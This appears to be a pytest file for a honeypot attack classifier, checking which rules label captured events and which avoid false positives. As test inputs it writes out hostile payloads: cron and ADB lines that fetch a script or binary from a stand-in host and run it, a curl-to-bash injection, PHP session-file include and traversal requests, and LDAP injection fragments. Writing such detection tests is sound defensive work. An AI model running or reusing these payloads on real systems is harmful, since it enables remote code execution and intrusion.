"""Rules that labelled the wrong thing, and one family of lines that was not labelled.

All measured in the 2026-11-27 fleet review; the counts are in the comment on each rule.
"""

from __future__ import annotations

import json
import time

import pytest

from honeylens.classification.attack_classifier import classify_event_row


def _rules(payload: str, protocol: str = "HTTP", **metadata) -> set[tuple[str, str]]:
    hits = classify_event_row(payload=payload, protocol=protocol, metadata=metadata or None)
    return {(a, r) for a, r, _ in hits}


def _redis_set(value: str) -> set[tuple[str, str]]:
    record = {"phase": "set", "key": "x1", "value": value, "dst_port": 6379}
    return _rules(json.dumps(record), "redis", **record)


# --- download and execute: the tool's name does not decide ---------------------------------

CRON = {
    "wget": "\n\n*/1 * * * * root wget -q -O- http://198.51.100.7:8443/deploy.sh | sh\n\n",
    "curl": "\n\n*/1 * * * * root curl -fsSL http://198.51.100.7:8443/deploy.sh | TM_NAME=a sh\n",
    "renamed curl": "\n\n*/2 * * * * root cd1 -fsSL http://198.51.100.7/x.sh | sh\n\n",
    "renamed wget": "\n\n*/2 * * * * root wd1 -q -O- http://198.51.100.7/x.sh | /bin/sh\n\n",
    "two-step installer": (
        '\n*/1 * * * * root /bin/sh -c \'curl -fsSL -o /tmp/.d "http://198.51.100.7:8443/d.sh"'
        ' || wget -q -O /tmp/.d "http://198.51.100.7:8443/d.sh"; TM_NAME=t sh /tmp/.d\'\n'
    ),
}


@pytest.mark.parametrize("tool", sorted(CRON))
def test_a_cron_line_that_fetches_and_runs_is_rce_whatever_fetches(tool):
    assert "RCE" in {a for a, _ in _redis_set(CRON[tool])}


def test_curl_with_flags_piped_to_a_shell_matches_the_curl_rule():
    assert ("RCE", "rce_curl_pipe") in _rules("x=;curl -fsSL http://198.51.100.7/a | bash")


def test_an_ordinary_value_is_not_rce():
    assert not _redis_set('session:42 {"user": "a", "schedule": "* * * * *"}')
    assert "RCE" not in {a for a, _ in _rules("GET /docs?u=http://example.org/a HTTP/1.1")}


# --- SMB_Command_Injection is a finding on SMB only -----------------------------------------


def test_the_word_wget_in_a_user_agent_is_not_rce():
    meta = {"dst_port": 80, "user_agent": "Wget/1.21.2", "headers": {"User-Agent": "Wget/1.21.2"}}
    assert "RCE" not in {a for a, _ in _rules("GET / HTTP/1.1 Wget/1.21.2", **meta)}


def test_the_same_words_on_the_smb_port_still_match():
    assert ("RCE", "SMB_Command_Injection") in _rules(
        "open pipe svcctl: cmd.exe /c whoami", "TCP", dst_port=445
    )


# --- router_default_creds --------------------------------------------------------------------


@pytest.mark.parametrize(
    "payload",
    [
        'GET / HTTP/1.1 "User-Agent": "Mozilla/5.0 AppleWebKit/537.36" admin password',
        '{"Accept": "application/xml", "data": {"username": "admin", "password": "x"}}',
        '{"event_type": "CREDENTIAL_CAPTURE", "data": {"username": "root", "password": "1"}}',
        '{"elapsed_ms": 226, "rootDomainNamingContext": "x", "defaultNamingContext": "y"}',
        "GET /api/v2/cmdb/system/admin/admin HTTP/1.1",
    ],
)
def test_a_fragment_of_another_word_is_not_a_router(payload):
    assert ("AUTH_ATTACK", "router_default_creds") not in _rules(payload, dst_port=80)


def test_a_router_named_with_default_credentials_still_matches():
    assert ("AUTH_ATTACK", "router_default_creds") in _rules(
        "login to router with admin / password", dst_port=80
    )


# --- java_ysoserial_gadgets ------------------------------------------------------------------


def test_a_seasonal_password_is_not_a_gadget_chain():
    assert "DESERIALIZE" not in {a for a, _ in _rules("username=admin&secretkey=Spring2026!")}
    assert "DESERIALIZE" not in {a for a, _ in _rules('{"password": "Spring1234"}')}


def test_a_gadget_chain_name_still_matches():
    assert ("DESERIALIZE", "java_ysoserial_gadgets") in _rules("ysoserial CommonsCollections5 x")
    assert ("DESERIALIZE", "java_ysoserial_gadgets") in _rules("payload=Spring1&cmd=id")


# --- LDAPI is an injection through something else, not a filter sent to a directory ----------

ROOTDSE = '{"phase": "search_request", "filter": "(objectClass=*)", "intent": "rootdse"}'


@pytest.mark.parametrize("port", [389, 636, 3268, 3269])
def test_a_presence_filter_on_an_ldap_port_is_not_an_injection(port):
    assert "LDAPI" not in {a for a, _ in _rules(ROOTDSE, "ldap", dst_port=port)}


def test_the_same_fragment_in_a_web_parameter_still_is():
    assert "LDAPI" in {a for a, _ in _rules("GET /login?user=*)(uid=*) HTTP/1.1", dst_port=80)}


# --- cost ------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "padding",
    ["curl " + "a" * 8000, "http://aaaa " * 650, "* * * * * " * 800, "gateway admin " * 550],
)
def test_the_new_patterns_stay_cheap_on_input_built_against_them(padding):
    start = time.perf_counter()
    classify_event_row(payload=padding, protocol="HTTP", metadata={"dst_port": 80})
    assert time.perf_counter() - start < 2.0


# --- PHP2Shell: the include stage carries the family's label ----------------------------------


@pytest.mark.parametrize(
    "request_line",
    [
        "GET /?file=/tmp/sess_cvh55c9baffdae380b7ac52 HTTP/1.1",
        "GET /index.php?page=/tmp/sessions/sess_rbld723j4jqgmxux0w HTTP/1.1",
        "GET /index.php?include=/var/lib/php/sessions/sess_rbld723j4jqgmxux0w HTTP/1.1",
        "GET /index.php5?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3D"
        "%2Ftmp%2Fsess_e297cd113e05b4900de1b934cb6f7140 HTTP/1.1",
        "GET /index.php5?page=....%2F%2F....%2F%2Ftmp%2Fsess_e297cd113e05b4900de1b934cb6f7140",
    ],
)
def test_a_request_that_includes_a_session_file_is_php2shell(request_line):
    assert ("PHP2SHELL", "php2shell_session_file_include") in _rules(request_line, dst_port=80)


@pytest.mark.parametrize(
    "request_line",
    [
        "GET /index.php?session=sess_rbld723j4jqgmxux0w HTTP/1.1",
        "GET /tmp/sess_rbld723j4jqgmxux0w HTTP/1.1",
        "GET /index.php?page=/tmp/sess_ HTTP/1.1",
    ],
)
def test_a_session_name_that_is_not_an_include_target_is_not(request_line):
    assert ("PHP2SHELL", "php2shell_session_file_include") not in _rules(request_line, dst_port=80)


# --- ADB: the text of a shell command is text ------------------------------------------------

_DROPPER = (
    "shell:cd /data/local/tmp; u=http://198.51.100.7:48180/spider.arm7; "
    "curl -o s $u || wget -O s $u; chmod 777 s; ./s"
)


def test_an_adb_shell_command_is_read_by_the_text_rules():
    hits = classify_event_row(
        payload=_DROPPER,
        protocol="adb",
        metadata={"phase": "shell_command", "payload": _DROPPER, "dst_port": 5555},
    )
    assert "RCE" in {h[0] for h in hits}


def test_an_adb_connect_banner_is_still_under_the_binary_gate():
    record = {"phase": "connect", "client_banner": _DROPPER, "dst_port": 5555}
    assert _rules(_DROPPER, "adb", **record) == set()
